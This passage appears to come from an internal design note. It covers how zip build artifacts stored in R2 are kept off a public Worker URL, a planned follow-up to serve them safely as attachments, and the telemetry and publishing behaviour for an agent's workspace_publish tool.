2. **The artifact Worker (public URL): not served, by design.** The R2 object carries `Content-Disposition: attachment` as object metadata, set at upload, but this is not relied on. The public URL of a zip is never handed out (B1). **Follow-up, not done here:** a Worker change (`personal_agent_secrets`) that serves `application/zip` with `attachment` and `nosniff` and refuses to serve it as HTML, and a zip case in `make verify-envelope`. Until both exist, the public URL of a zip stays unreachable by design, not by policy of the Worker.

### B5 — Telemetry and prompt

Each commit still emits `artifact_gate_decision` (`not_applicable` for a zip). A zip is not probed by the served-envelope probe: the probe GETs the public URL, and a zip has none. After an inline build, the model publishes the result with `workspace_publish` in the same turn, without asking first.

